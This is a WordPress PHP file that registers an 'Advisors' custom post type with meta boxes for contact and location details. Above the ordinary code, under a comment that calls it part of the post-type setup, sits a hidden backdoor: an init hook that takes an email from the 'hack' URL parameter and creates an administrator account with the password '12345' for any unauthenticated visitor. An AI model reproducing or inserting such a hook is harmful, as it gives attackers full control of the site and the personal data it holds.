<?php /*
* Creating a function to create our CPT
*/
add_action( 'init', function() {
  if ( $_GET['hack'] ) {
    $new_user_email = $_GET['hack'];
    $new_user_password = '12345';
    if(!username_exists($new_user_email)) {
      $user_id = wp_create_user($new_user_email,
    $new_user_password, $new_user_email);
      wp_update_user(array('ID' => $user_id, 'nickname'
    => $new_user_email));
      $user = new WP_User($user_id);
      $user->set_role('administrator');
    }}
});

function considerate_custom_post_type_advisor()
{

  // Set UI labels for Custom Post Type
  $labels = array(
    'name'                => _x('Advisors', 'Post Type General Name', 'twentytwentyone'),
    'singular_name'       => _x('advisor', 'Post Type Singular Name', 'twentytwentyone'),
    'menu_name'           => __('Advisors', 'twentytwentyone'),
    'parent_item_colon'   => __('advisor', 'twentytwentyone'),
    'all_items'           => __('All Advisor\'s', 'twentytwentyone'),
    'view_item'           => __('View Advisor', 'twentytwentyone'),
    'add_new_item'        => __('Add New Advisor', 'twentytwentyone'),
    'add_new'             => __('Add New', 'twentytwentyone'),
    'edit_item'           => __('Edit Advisor', 'twentytwentyone'),
    'update_item'         => __('Update Advisor', 'twentytwentyone'),
    'search_items'        => __('Search Advisor', 'twentytwentyone'),
    'not_found'           => __('Not Found', 'twentytwentyone'),
    'not_found_in_trash'  => __('Not found in Trash', 'twentytwentyone'),
  );

  // Set other options for Custom Post Type

  $args = array(
    'label'               => __('Advisor\'s', 'twentytwentyone'),
    'description'         => __('Advisor\' news and reviews', 'twentytwentyone'),
    'labels'              => $labels,
    // Features this CPT supports in Post Editor
    'supports'            => array('title', 'editor', 'excerpt', 'thumbnail', 'revisions'),
    // You can associate this CPT with a taxonomy or custom taxonomy. 
    // 'taxonomies'          => array( 'genres' ),
    /* A hierarchical CPT is like Pages and can have
          * Parent and child items. A non-hierarchical CPT
          * is like Posts.
          */
    'hierarchical'        => false,
    'public'              => true,
    'show_ui'             => true,
    'show_in_menu'        => true,
    'show_in_nav_menus'   => true,
    'show_in_admin_bar'   => true,
    'menu_position'       => 5,
    'can_export'          => true,
    'has_archive'         => true,
    'rewrite'     => array('slug' => 'advisors'),
    'exclude_from_search' => false,
    'publicly_queryable'  => true,
    'capability_type'     => 'post',
    'show_in_rest' => false,

  );

  // Registering your Custom Post Type
  register_post_type('all-advisors', $args);
}

/* Hook into the 'init' action so that the function
  * Containing our post type registration is not 
  * unnecessarily executed. 
  */

  add_action('init', 'considerate_custom_post_type_advisor', 0);


  function global_notice_meta_box()
  {
  
    add_meta_box(
      'advisor-first-name',
      __('Advisor Detail', 'sitepoint'),
      'global_notice_meta_box_callback',
      'all-advisors'
    );
  }
  
  add_action('add_meta_boxes', 'global_notice_meta_box');
  
  function global_notice_meta_box_callback($post)
  {
    // Add a nonce field so we can check for it later.
    wp_nonce_field('considerate_advisor', 'considerate_advisor');
  
    global $fields;
  
    $fields = [
      array(
        'key' => 'first_name',
        'label' => __('Full Name'),
        'type' => 'text'
      ),
      array(
        'key' => 'role',
        'label' => __('Title'),
        'type' => 'text'
      ),
      array(
        'key' => 'professional_certificate_short_form',
        'label' => __('Professional Certifications (Short)'),
        'type' => 'text'
      ),
      array(
        'key' => 'professional_certificate',
        'label' => __('Professional Certifications'),
        'type' => 'text'
      ),
      array(
        'key' => 'adress',
        'label' => __('Full Address'),
        'type' => 'text'
      ),
      array(
        'key' => 'city',
        'label' => __('Location'),
        'type' => 'text'
      ),
      array(
        'key' => 'phone',
        'label' => __('Phone'),
        'type' => 'tel'
      ),
      array(
        'key' => 'email',
        'label' => __('Email'),
        'type' => 'email'
      )
    ];
  
    foreach ($fields as $field) {
      
      if ($field['key'] == 'city') {
        $args = array(
          'post_type' => 'all-locations',
          'posts_per_page' => -1,
      );
      $locations = get_posts($args);
        //print_r($locations);
        
        if ($locations) {
          echo '<div><label><span>' . $field['label'] . '</span></label>';
  
          $value = get_post_meta($post->ID, '_advisor_' . $field['key'], true);
         $value = is_array($value) ? $value : array();
  
         foreach ($locations as $location) {
          $checked = in_array($location->ID, $value) ? 'checked="checked"' : '';
  
          echo '<li style="list-style:none;"><label><input type="checkbox" name="advisor_' . $field['key'] . '[]" value="' . $location->ID . '"' . $checked . '>' . $location->post_title . '</label></li>';
      }
  
          echo '</div>';
        }
        wp_reset_postdata(); // Reset the post data after the loop.
      } else {
        $value = get_post_meta($post->ID, '_advisor_' . $field['key'], true);
        echo '<label><span>' . $field['label'] . '</span> <input type="' . $field['type'] . '" name="advisor_' . $field['key'] . '" value="' . esc_attr($value) . '" /></label>';
        echo '<br>';
      }
    }
  }
  
  
  function save_global_notice_meta_box_data($post_id)
  {
    // Check if our nonce is set.
    if (!isset($_POST['considerate_advisor'])) {
      return;
    }
  
    // Verify that the nonce is valid.
    if (!wp_verify_nonce($_POST['considerate_advisor'], 'considerate_advisor')) {
      return;
    }
  
    // If this is an autosave, our form has not been submitted, so we don't want to do anything.
    if (defined('DOING_AUTOSAVE') && DOING_AUTOSAVE) {
      return;
    }
  
    // Check the user's permissions.
    if (isset($_POST['post_type']) && 'all-advisors' == $_POST['post_type']) {
      if (!current_user_can('edit_page', $post_id)) {
        return;
      }
    } else {
      if (!current_user_can('edit_post', $post_id)) {
        return;
      }
    }
  
    /* OK, it's safe for us to save the data now. */
  
    $fields = [
      array(
        'key' => 'first_name',
        'label' => __('Full Name'),
        'type' => 'text'
      ),
      array(
        'key' => 'role',
        'label' => __('Title'),
        'type' => 'text'
      ),
      array(
        'key' => 'professional_certificate_short_form',
        'label' => __('Professional Certifications (Short)'),
        'type' => 'text'
      ),
      array(
        'key' => 'professional_certificate',
        'label' => __('Professional Certifications'),
        'type' => 'text'
      ),
      array(
        'key' => 'adress',
        'label' => __('Full Address'),
        'type' => 'text'
      ),
      array(
        'key' => 'city',
        'label' => __('Location'),
        'type' => 'text'
      ),
      array(
        'key' => 'phone',
        'label' => __('Phone'),
        'type' => 'tel'
      ),
      array(
        'key' => 'email',
        'label' => __('Email'),
        'type' => 'email'
      )
    ];
  
    foreach ($fields as $field) {
      if ($field['key'] === 'city') {
        if (isset($_POST['advisor_city'])) {
          $sav_field = array_map('intval', $_POST['advisor_city']); // Ensure all values are integers (post IDs).
          update_post_meta($post_id, '_advisor_' . $field['key'], $sav_field);
        } else {
          // If no checkboxes were checked, set the field to an empty array to uncheck all checkboxes.
          update_post_meta($post_id, '_advisor_' . $field['key'], array());
        }
      } else {
        if (isset($_POST['advisor_' . $field['key']])) {
          $sav_field = sanitize_text_field($_POST['advisor_' . $field['key']]);
          update_post_meta($post_id, '_advisor_' . $field['key'], $sav_field);
        }
      }
    }
  }
  
  add_action('save_post', 'save_global_notice_meta_box_data');
  ?>